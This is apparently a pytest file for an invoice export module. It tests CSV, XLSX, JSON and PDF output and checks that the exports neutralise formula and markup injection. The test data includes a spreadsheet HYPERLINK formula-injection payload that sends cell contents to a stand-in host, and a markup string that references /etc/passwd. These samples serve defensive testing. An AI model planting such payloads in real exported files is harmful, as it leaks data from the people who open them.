"""Generadores de exportación: contenido, formatos y protección frente a inyecciones."""

import csv
import io
import json
import uuid
import zipfile
from datetime import UTC, date, datetime
from decimal import Decimal
from typing import Any

import pymupdf
import pytest
from openpyxl import load_workbook

from app.domain.dates import MADRID
from app.exports.formats import (
    filename,
    neutralize_formula,
    to_csv,
    to_json,
    to_pdf,
    to_xlsx,
    totals_by_currency,
)
from app.exports.model import ExportInvoice, ExportMeta, ExportTax

MALICIOUS = '=HYPERLINK("http://ejemplo.invalid/?d="&A1;"Pulsa")'


def invoice(**fields: Any) -> ExportInvoice:
    values: dict[str, Any] = {
        "id": uuid.uuid4(),
        "status": "validated",
        "payment_status": "pending",
        "invoice_number": "F-2026/001",
        "issue_date": date(2026, 11, 3),
        "due_date": date(2026, 12, 3),
        "paid_at": None,
        "supplier_name": "Papelería Ejemplo S.L.",
        "supplier_tax_id": "B00000000",
        "category": "Material de oficina",
        "subtotal": Decimal("100.00"),
        "tax_total": Decimal("21.00"),
        "withholding_total": None,
        "total": Decimal("121.00"),
        "currency": "EUR",
        "tags": ("oficina",),
        "notes": None,
        "created_at": datetime(2026, 11, 4, 9, 30, tzinfo=UTC),
        "taxes": (
            ExportTax(
                kind="iva", rate=Decimal("21.00"), base=Decimal("100.00"), amount=Decimal("21.00")
            ),
        ),
    }
    values.update(fields)
    return ExportInvoice(**values)


def meta(*invoices: ExportInvoice) -> ExportMeta:
    return ExportMeta(
        organization="Ana Prueba",
        generated_at=datetime(2026, 12, 18, 10, 15, tzinfo=MADRID),
        filters=(("Periodo", "Todas las fechas"), ("Estados", "Confirmada")),
        invoices=invoices,
    )


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("=1+1", "'=1+1"),
        ("+34 600", "'+34 600"),
        ("-2+3", "'-2+3"),
        ("@SUM(A1)", "'@SUM(A1)"),
        ("\t=1", "'\t=1"),
        ("\r=1", "'\r=1"),
        ("Papelería = buena", "Papelería = buena"),
        ("", ""),
    ],
)
def test_neutralize_formula(text: str, expected: str) -> None:
    assert neutralize_formula(text) == expected


def test_csv_is_for_spanish_excel_and_neutralizes_formulas() -> None:
    data = to_csv(
        meta(
            invoice(),
            invoice(
                supplier_name=MALICIOUS,
                invoice_number="-123",
                notes="@cmd",
                total=Decimal("-12.50"),
                subtotal=None,
                issue_date=None,
                tags=(),
            ),
        )
    )
    assert data.startswith("\ufeff".encode())  # BOM: Excel abre bien las tildes
    rows = list(csv.reader(io.StringIO(data.decode("utf-8-sig")), delimiter=";"))
    header, first, second = rows
    assert header[:4] == ["Número", "Fecha de emisión", "Vencimiento", "Proveedor"]
    col = {name: i for i, name in enumerate(header)}
    assert first[col["Fecha de emisión"]] == "03/11/2026"
    assert first[col["Total"]] == "121,00"
    assert first[col["Pago"]] == "Pendiente"
    assert first[col["Estado"]] == "Confirmada"
    assert second[col["Proveedor"]] == "'" + MALICIOUS
    assert second[col["Número"]] == "'-123"
    assert second[col["Notas"]] == "'@cmd"
    # Los importes negativos los genera el sistema: siguen siendo números.
    assert second[col["Total"]] == "-12,50"
    assert second[col["Base imponible"]] == "" and second[col["Fecha de emisión"]] == ""


def test_xlsx_has_typed_cells_and_no_formulas() -> None:
    data = to_xlsx(
        meta(invoice(), invoice(supplier_name=MALICIOUS, notes="ok\x00\x07", status="needs_review"))
    )
    # Ninguna celda del libro es una fórmula.
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        for name in z.namelist():
            if name.startswith("xl/worksheets/"):
                assert b"<f>" not in z.read(name) and b"<f " not in z.read(name)

    wb = load_workbook(io.BytesIO(data))
    assert wb.sheetnames == ["Facturas", "Impuestos", "Información"]
    ws = wb["Facturas"]
    header = [c.value for c in ws[1]]
    col = {name: i + 1 for i, name in enumerate(header)}
    total = ws.cell(row=2, column=col["Total"])
    assert total.value == 121 and total.number_format == "#,##0.00"
    assert ws.cell(row=2, column=col["Fecha de emisión"]).value == datetime(2026, 11, 3)
    supplier = ws.cell(row=3, column=col["Proveedor"])
    assert supplier.value == MALICIOUS and supplier.data_type == "s" and supplier.quotePrefix
    assert ws.cell(row=3, column=col["Notas"]).value == "ok"  # caracteres de control fuera
    assert ws.cell(row=3, column=col["Pago"]).value is None  # sin confirmar: sin pago
    assert ws.freeze_panes == "A2"

    taxes = wb["Impuestos"]
    assert [c.value for c in taxes[2]][:4] == [
        "F-2026/001",
        datetime(2026, 11, 3),
        "Papelería Ejemplo S.L.",
        "IVA",
    ]
    assert taxes.max_row == 3  # cabecera + una línea por factura

    info = {row[0].value: row[1].value for row in wb["Información"].iter_rows()}
    assert info["Organización"] == "Ana Prueba" and info["Facturas"] == "2"
    assert info["Estados"] == "Confirmada"


def test_json_uses_text_money_and_iso_dates() -> None:
    body = json.loads(to_json(meta(invoice(), invoice(status="failed", total=None, taxes=()))))
    assert body["count"] == 2
    assert body["filters"] == {"Periodo": "Todas las fechas", "Estados": "Confirmada"}
    first, second = body["invoices"]
    assert first["total"] == "121.00" and first["issue_date"] == "2026-11-03"
    assert first["supplier"] == {"name": "Papelería Ejemplo S.L.", "tax_id": "B00000000"}
    assert first["taxes"] == [{"kind": "iva", "rate": "21.00", "base": "100.00", "amount": "21.00"}]
    assert first["payment_status"] == "pending"
    assert second["total"] is None and second["payment_status"] is None


def _pdf_text(data: bytes) -> str:
    with pymupdf.open(stream=data, filetype="pdf") as doc:  # type: ignore[no-untyped-call]
        return "\n".join(page.get_text() for page in doc)


def test_pdf_report_escapes_markup_and_separates_currencies() -> None:
    hostile = '<img src="/etc/passwd"/><b>Proveedor</b> & Cía'
    data = to_pdf(
        meta(
            invoice(),
            invoice(supplier_name=hostile, total=Decimal("1234.50"), category=None),
            invoice(currency="USD", total=Decimal("50.00"), supplier_name="US Corp"),
            invoice(status="needs_review"),
        )
    )
    assert data.startswith(b"%PDF")
    text = _pdf_text(data)
    assert "Informe de facturas" in text and "Ana Prueba" in text
    assert hostile in text.replace("\n", "")  # se muestra tal cual, no se interpreta
    assert "1.234,50 €" in text and "50,00 USD" in text
    assert "Sin categoría" in text
    assert "Incluye 1 factura(s) sin confirmar" in text


def test_pdf_without_invoices() -> None:
    assert "No hay facturas con estos filtros." in _pdf_text(to_pdf(meta()))


def test_totals_never_mix_currencies() -> None:
    sums = totals_by_currency(
        [invoice(), invoice(total=Decimal("0.10")), invoice(currency="USD", total=Decimal("5"))]
    )
    assert sums["EUR"]["total"] == Decimal("121.10")
    assert sums["USD"]["total"] == Decimal("5")


def test_filename() -> None:
    when = datetime(2026, 12, 18, tzinfo=MADRID)
    assert filename("xlsx", when) == "finesba-facturas-2026-12-18.xlsx"
    assert filename("pdf", when) == "finesba-informe-2026-12-18.pdf"
